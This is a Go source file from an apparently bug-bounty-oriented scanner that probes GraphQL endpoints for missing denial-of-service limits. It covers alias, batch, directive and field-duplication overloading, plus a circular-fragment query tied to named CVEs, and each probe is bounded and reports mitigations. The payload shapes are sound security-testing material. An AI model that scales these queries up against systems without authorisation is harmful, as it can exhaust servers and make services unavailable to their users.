// This file covers GraphQL's structural Denial-of-Service techniques:
// alias overloading, array-based query batching, directive overloading,
// field duplication, and circular-fragment complexity bypass (the
// mechanism behind CVE-2024-40094/CVE-2025-32031-style issues). Every
// probe here only ever touches `__typename` -- a zero-cost meta-field
// resolved by the GraphQL execution engine itself, never a real
// resolver/database call -- so even a moderately large count is safe
// against a real target; what's being measured is whether the SERVER'S
// OWN protective limits (alias/field/directive/batch counts, fragment-
// cycle detection) exist at all, the same bounded-but-real probes
// graphql-cop uses by default against production endpoints.
package graphqlscan

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/rawreq"
)

const (
	aliasOverloadCount     = 500
	batchDoSCount          = 50
	directiveOverloadCount = 500
	fieldDuplicationCount  = 300
	dosProbeTimeout        = 20 * time.Second

	// fieldDuplicationMinGap is the absolute floor (alongside the 5x
	// ratio check) TestFieldDuplication requires before reporting a
	// finding -- see the check's own comment for why a ratio alone
	// isn't enough.
	fieldDuplicationMinGap = 200 * time.Millisecond
)

func postJSON(ctx context.Context, endpointURL, body string) (status int, respBody []byte, rawReq string, elapsed time.Duration, err error) {
	client := newClient(ctx)
	client.Timeout = dosProbeTimeout
	return postJSONWithClient(ctx, client, endpointURL, body)
}

// postJSONWithClient is postJSON's counterpart for a caller that needs
// a SPECIFIC client -- an already-authenticated role session
// (TestMutationVerticalBOLA), or one client reused across several
// calls (TestNodeQueryFieldDisclosure's harvest-then-query sequence)
// rather than a fresh, unauthenticated one built fresh per request.
func postJSONWithClient(ctx context.Context, client *http.Client, endpointURL, body string) (status int, respBody []byte, rawReq string, elapsed time.Duration, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpointURL, bytes.NewBufferString(body))
	if err != nil {
		return 0, nil, "", 0, err
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq = rawreq.Capture(req)
	start := time.Now()
	resp, err := client.Do(req)
	elapsed = time.Since(start)
	if err != nil {
		return 0, nil, rawReq, elapsed, err
	}
	defer resp.Body.Close()
	respBody, err = io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	return resp.StatusCode, respBody, rawReq, elapsed, err
}

// hasGraphQLErrors reports whether body carries a non-empty top-level
// "errors" array -- the signal that the server itself rejected the
// query (a depth/complexity/count limit doing its job), as opposed to
// executing it in full.
func hasGraphQLErrors(body []byte) bool {
	var parsed struct {
		Errors []json.RawMessage `json:"errors"`
	}
	if err := json.Unmarshal(body, &parsed); err != nil {
		return false
	}
	return len(parsed.Errors) > 0
}

// TestAliasOverload requests the same zero-cost field aliasOverloadCount
// times in a single query (`alias0:__typename ... alias499:__typename`).
// A server without alias/complexity limits resolves and returns all of
// them; one that's protected rejects the query outright with an error
// (too many aliases/fields, complexity exceeded, etc.).
func TestAliasOverload(ctx context.Context, endpointURL string) Finding {
	var b strings.Builder
	b.WriteString("query bbtoolAliasOverload {")
	for i := 0; i < aliasOverloadCount; i++ {
		b.WriteString(" alias")
		b.WriteString(strconv.Itoa(i))
		b.WriteString(":__typename")
	}
	b.WriteString(" }")
	payload, _ := json.Marshal(map[string]string{"query": b.String()})

	status, body, rawReq, elapsed, err := postJSON(ctx, endpointURL, string(payload))
	if err != nil || status == 0 {
		return Finding{}
	}
	if hasGraphQLErrors(body) {
		return Finding{}
	}
	var parsed struct {
		Data map[string]any `json:"data"`
	}
	if err := json.Unmarshal(body, &parsed); err != nil || len(parsed.Data) < aliasOverloadCount/2 {
		return Finding{}
	}
	return Finding{
		Title:    "GraphQL alias overloading accepted (DoS risk)",
		Severity: SeverityMedium, Exploited: true,
		Description: fmt.Sprintf("Requesting the same zero-cost field %d times via aliases in a single query resolved all of "+
			"them with no rejection (took %s). A real, computationally expensive field requested the same way (instead of "+
			"the harmless __typename used for this safe probe) could exhaust CPU/memory/database connections from a single "+
			"HTTP request. Mitigate with an alias-count limit or query complexity analysis.",
			aliasOverloadCount, elapsed.Round(time.Millisecond)),
		Evidence: fmt.Sprintf("resolved %d/%d aliased fields", len(parsed.Data), aliasOverloadCount),
		URL:      endpointURL, RawRequest: rawReq,
	}
}

// TestArrayBatchDoS extends the existing (2-query, informational)
// TestBatching probe up to batchDoSCount independent queries in a
// single array-batched HTTP request, to check specifically for a
// missing BATCH-SIZE limit (a distinct DoS risk from the smaller
// recon-level batching finding TestBatching already reports).
func TestArrayBatchDoS(ctx context.Context, endpointURL string) Finding {
	entries := make([]string, batchDoSCount)
	for i := range entries {
		entries[i] = `{"query":"query cop { __typename }"}`
	}
	body := "[" + strings.Join(entries, ",") + "]"

	status, respBody, rawReq, elapsed, err := postJSON(ctx, endpointURL, body)
	if err != nil || status == 0 {
		return Finding{}
	}
	var arr []json.RawMessage
	if err := json.Unmarshal(respBody, &arr); err != nil || len(arr) < batchDoSCount {
		return Finding{}
	}
	// A matching ARRAY LENGTH alone isn't proof each entry actually
	// executed -- found live as a real false-positive gap: a server
	// that rejects batching by returning N error objects wrapped in an
	// array (the same length as the request) still passed this check.
	// Mirror TestAliasOverload's own discipline just above: require at
	// least half the entries to carry a real, non-empty "data" field.
	executed := 0
	for _, entry := range arr {
		var parsed struct {
			Data map[string]any `json:"data"`
		}
		if json.Unmarshal(entry, &parsed) == nil && len(parsed.Data) > 0 {
			executed++
		}
	}
	if executed < batchDoSCount/2 {
		return Finding{}
	}
	return Finding{
		Title:    "GraphQL array-based query batching has no size limit (DoS risk)",
		Severity: SeverityMedium, Exploited: true,
		Description: fmt.Sprintf("Batching %d independent queries into a single HTTP request executed at least %d of them "+
			"(confirmed by a real, non-empty \"data\" field in each, not just a matching array length) with no batch-size "+
			"rejection (took %s). Sent with a larger batch size or computationally expensive queries instead of the harmless "+
			"__typename used here, this can overwhelm the backend (CPU, memory, database connections) from a single request. "+
			"Mitigate by capping the number of operations accepted per batched request.",
			batchDoSCount, executed, elapsed.Round(time.Millisecond)),
		Evidence: fmt.Sprintf("%d/%d batched queries executed (confirmed via real data field)", executed, batchDoSCount),
		URL:      endpointURL, RawRequest: rawReq,
	}
}

// TestDirectiveOverload repeats the universally-declared `@include`
// directive (part of the GraphQL spec itself, so this works regardless
// of which custom directives a particular schema declares) directiveOverloadCount
// times on a single harmless field.
func TestDirectiveOverload(ctx context.Context, endpointURL string) Finding {
	var b strings.Builder
	b.WriteString("query bbtoolDirectiveOverload { __typename")
	for i := 0; i < directiveOverloadCount; i++ {
		b.WriteString(" @include(if: true)")
	}
	b.WriteString(" }")
	payload, _ := json.Marshal(map[string]string{"query": b.String()})

	status, body, rawReq, elapsed, err := postJSON(ctx, endpointURL, string(payload))
	if err != nil || status == 0 {
		return Finding{}
	}
	if hasGraphQLErrors(body) || !isSuccessfulGraphQLResponse(body) {
		return Finding{}
	}
	return Finding{
		Title:    "GraphQL directive overloading accepted (DoS risk)",
		Severity: SeverityMedium, Exploited: true,
		Description: fmt.Sprintf("Repeating the standard `@include` directive %d times on a single field executed successfully "+
			"with no rejection (took %s). A parser/executor that repeatedly processes the same directive logic without a "+
			"limit can be driven into high CPU/memory usage by a query with thousands of duplicate directives -- this is "+
			"the same class of issue as CVE-2024-47614 (async-graphql). Mitigate with a per-field/per-query directive-count limit.",
			directiveOverloadCount, elapsed.Round(time.Millisecond)),
		Evidence: string(body),
		URL:      endpointURL, RawRequest: rawReq,
	}
}

// TestFieldDuplication repeats the same field name (no alias -- per the
// GraphQL spec, identical selections normally MERGE, so the response
// always shows exactly one value regardless of internal behavior)
// fieldDuplicationCount times, and compares response time against a
// single-field baseline. A safe/optimized engine dedupes before
// resolving, so timing stays flat; one that naively re-resolves every
// duplicate gets measurably slower as the count grows -- the only
// externally-observable signal for this specific technique, which is
// why this is reported as a softer, timing-based finding rather than a
// direct "N resolutions occurred" claim.
func TestFieldDuplication(ctx context.Context, endpointURL string) Finding {
	baselinePayload := `{"query":"query cop { __typename }"}`
	_, baseBody, _, baseElapsed, err := postJSON(ctx, endpointURL, baselinePayload)
	if err != nil || hasGraphQLErrors(baseBody) {
		return Finding{}
	}

	var b strings.Builder
	b.WriteString("query cop {")
	for i := 0; i < fieldDuplicationCount; i++ {
		b.WriteString(" __typename")
	}
	b.WriteString(" }")
	payload, _ := json.Marshal(map[string]string{"query": b.String()})

	status, body, rawReq, elapsed, err := postJSON(ctx, endpointURL, string(payload))
	if err != nil || status == 0 {
		return Finding{}
	}
	if hasGraphQLErrors(body) || !isSuccessfulGraphQLResponse(body) {
		return Finding{} // rejected outright -- either a real limit, or the field-count itself is capped
	}
	// A bare ratio against a tiny baseline is fragile to ordinary
	// jitter (a GC pause or scheduler hiccup that happens to land on
	// just the baseline request inflates baseElapsed*5 enough to mask
	// a real slowdown) -- confirmed live as a real, if infrequent,
	// test flake under a busy test-suite run. Requiring an absolute
	// floor on top of the ratio, the same discipline this project's
	// other timing-based checks (cmdinjection, log4shell, smuggling)
	// already use, fixes it without weakening the real signal: a
	// genuine 300x-duplication slowdown clears both easily.
	if baseElapsed <= 0 || elapsed < baseElapsed*5 || elapsed-baseElapsed < fieldDuplicationMinGap {
		return Finding{} // no meaningful slowdown -- looks like the engine dedupes before resolving, the safe case
	}
	return Finding{
		Title: "GraphQL field duplication accepted with a measurable slowdown (DoS risk)",
		// Exploited deliberately false -- the description below says
		// outright "not a confirmed exploit," which Exploited:true would
		// contradict. Unlike this file's other timing checks, there's no
		// reproduction step here and no absolute-floor-plus-ratio applied
		// to a second independent request.
		Severity: SeverityLow, Exploited: false,
		Description: fmt.Sprintf("Repeating the same field name %d times with no alias (which the GraphQL spec requires the "+
			"response to MERGE into a single value either way, so this can't be confirmed from the response shape alone) "+
			"took %s, vs %s for a single instance -- a >5x slowdown suggesting the engine resolves each duplicate "+
			"separately rather than deduplicating before execution. With a real (non-free) field instead of __typename, "+
			"this could mean N redundant resolver/database calls per request. Treat as a soft signal to verify manually "+
			"against a field with real resolution cost, not a confirmed exploit.",
			fieldDuplicationCount, elapsed.Round(time.Millisecond), baseElapsed.Round(time.Millisecond)),
		Evidence: fmt.Sprintf("baseline=%s, %dx duplication=%s", baseElapsed.Round(time.Millisecond), fieldDuplicationCount, elapsed.Round(time.Millisecond)),
		URL:      endpointURL, RawRequest: rawReq,
	}
}

const circularFragmentQuery = `{"query":"fragment A on Query { ...B }\nfragment B on Query { ...A }\nquery { ...A }"}`

// TestCircularFragmentComplexity sends a pair of fragments that
// reference each other (A includes B, B includes A) -- a query shape
// the GraphQL spec requires every compliant validator to reject via
// fragment-cycle detection, near-instantly, before execution ever
// starts. The CVE-2024-40094 (graphql-java) and CVE-2025-32031 (Apollo
// Gateway query-planner) issues are both variations on a validator/
// planner that fails to catch this before doing expensive work. A
// clean, fast rejection is the safe case (no finding); a slow response
// or an outright context-deadline timeout is reported as a DoS-risk
// finding -- this never retries or escalates the payload size, so it
// can't actually wedge a real vulnerable server for long.
func TestCircularFragmentComplexity(ctx context.Context, endpointURL string) Finding {
	return circularFragmentProbe(ctx, endpointURL, dosProbeTimeout, 2*time.Second, 5*time.Second)
}

// circularFragmentAttempt is one POST of circularFragmentQuery. timedOut
// is true only when the context deadline (not some other transport
// error) is why client.Do failed.
func circularFragmentAttempt(ctx context.Context, endpointURL string, timeout time.Duration) (timedOut bool, elapsed time.Duration, body []byte, rawReq string, err error) {
	probeCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	req, reqErr := http.NewRequestWithContext(probeCtx, http.MethodPost, endpointURL, bytes.NewBufferString(circularFragmentQuery))
	if reqErr != nil {
		return false, 0, nil, "", reqErr
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq = rawreq.Capture(req)
	client := newClient(ctx)
	client.Timeout = timeout

	start := time.Now()
	resp, doErr := client.Do(req)
	elapsed = time.Since(start)
	if doErr != nil {
		return probeCtx.Err() != nil, elapsed, nil, rawReq, doErr
	}
	defer resp.Body.Close()
	body, _ = io.ReadAll(io.LimitReader(resp.Body, 32*1024))
	return false, elapsed, body, rawReq, nil
}

// circularFragmentProbe is the timeout-parameterized implementation
// behind TestCircularFragmentComplexity -- split out so tests can use
// short, fast timeouts/thresholds instead of the real defaults above.
//
// A single slow/timed-out response is not enough on its own: a cold TLS
// handshake, a DNS hiccup, or the target being briefly loaded for
// reasons having nothing to do with this query can produce the exact
// same signal. Same discipline as this project's other timing-based
// checks (redos.go, cmdinjection, log4shell): repeat the identical
// probe once before ever setting Exploited:true, and report an
// unreproduced result as a softer, non-exploited finding instead of
// silently dropping it.
func circularFragmentProbe(ctx context.Context, endpointURL string, timeout, fastRejectThreshold, slowThreshold time.Duration) Finding {
	timedOut, elapsed, body, rawReq, err := circularFragmentAttempt(ctx, endpointURL, timeout)
	if err != nil && !timedOut {
		return Finding{}
	}
	if err == nil && hasGraphQLErrors(body) && elapsed < fastRejectThreshold {
		return Finding{} // rejected quickly -- fragment-cycle detection is working
	}
	suspicious := timedOut || elapsed >= slowThreshold
	if !suspicious {
		return Finding{}
	}

	timedOut2, elapsed2, _, _, err2 := circularFragmentAttempt(ctx, endpointURL, timeout)
	reproduced := (timedOut && timedOut2) || (!timedOut && err2 == nil && elapsed2 >= slowThreshold)

	if timedOut {
		desc := fmt.Sprintf("Sending two fragments that reference each other (A includes B, B includes A) did not "+
			"get any response within %s -- the request timed out. Every spec-compliant GraphQL validator must reject a "+
			"fragment cycle immediately, before execution; a server that instead hangs on it is vulnerable to the same "+
			"class of issue as CVE-2024-40094 (graphql-java) and CVE-2025-32031 (Apollo Gateway) -- a small number of "+
			"such requests can make the service unresponsive.",
			timeout)
		title := "GraphQL circular-fragment query causes a hang (DoS risk)"
		if reproduced {
			desc += " The exact same query was repeated on a fresh request and timed out again, independently -- an " +
				"unrelated one-off (cold connection, transient load) essentially never reproduces deterministically like this."
		} else {
			desc += " The exact same query was repeated on a fresh request to rule out a one-off cause (cold connection, " +
				"transient load) and did NOT time out the second time -- treat as best-effort evidence, not a confirmed hang."
			title = "GraphQL circular-fragment query timed out once, not reproduced (possible DoS risk)"
		}
		return Finding{
			Title:    title,
			Severity: SeverityHigh, Exploited: reproduced,
			Description: desc,
			Evidence:    circularFragmentQuery,
			URL:         endpointURL, RawRequest: rawReq,
		}
	}

	desc := fmt.Sprintf("Sending two fragments that reference each other (A includes B, B includes A) took %s to "+
		"respond -- much slower than the near-instant rejection a spec-compliant fragment-cycle check should produce. "+
		"Worth verifying manually whether this scales into a real DoS with a slightly larger fragment chain (the same "+
		"class of issue as CVE-2024-40094/CVE-2025-32031); this probe deliberately did not escalate the payload to avoid "+
		"actually degrading the target.",
		elapsed.Round(time.Millisecond))
	if reproduced {
		desc += fmt.Sprintf(" The exact same query was repeated on a fresh request and was slow again (%s), independently -- "+
			"an unrelated one-off (GC pause, transient load) essentially never reproduces deterministically like this.",
			elapsed2.Round(time.Millisecond))
	} else {
		desc += " The exact same query was repeated on a fresh request to rule out a one-off cause and was NOT slow the " +
			"second time -- treat as best-effort evidence, not a confirmed exploit."
	}
	return Finding{
		Title:    "GraphQL circular-fragment query is unusually slow (possible DoS risk)",
		Severity: SeverityMedium, Exploited: reproduced,
		Description: desc,
		Evidence:    fmt.Sprintf("response time: %s", elapsed.Round(time.Millisecond)),
		URL:         endpointURL, RawRequest: rawReq,
	}
}
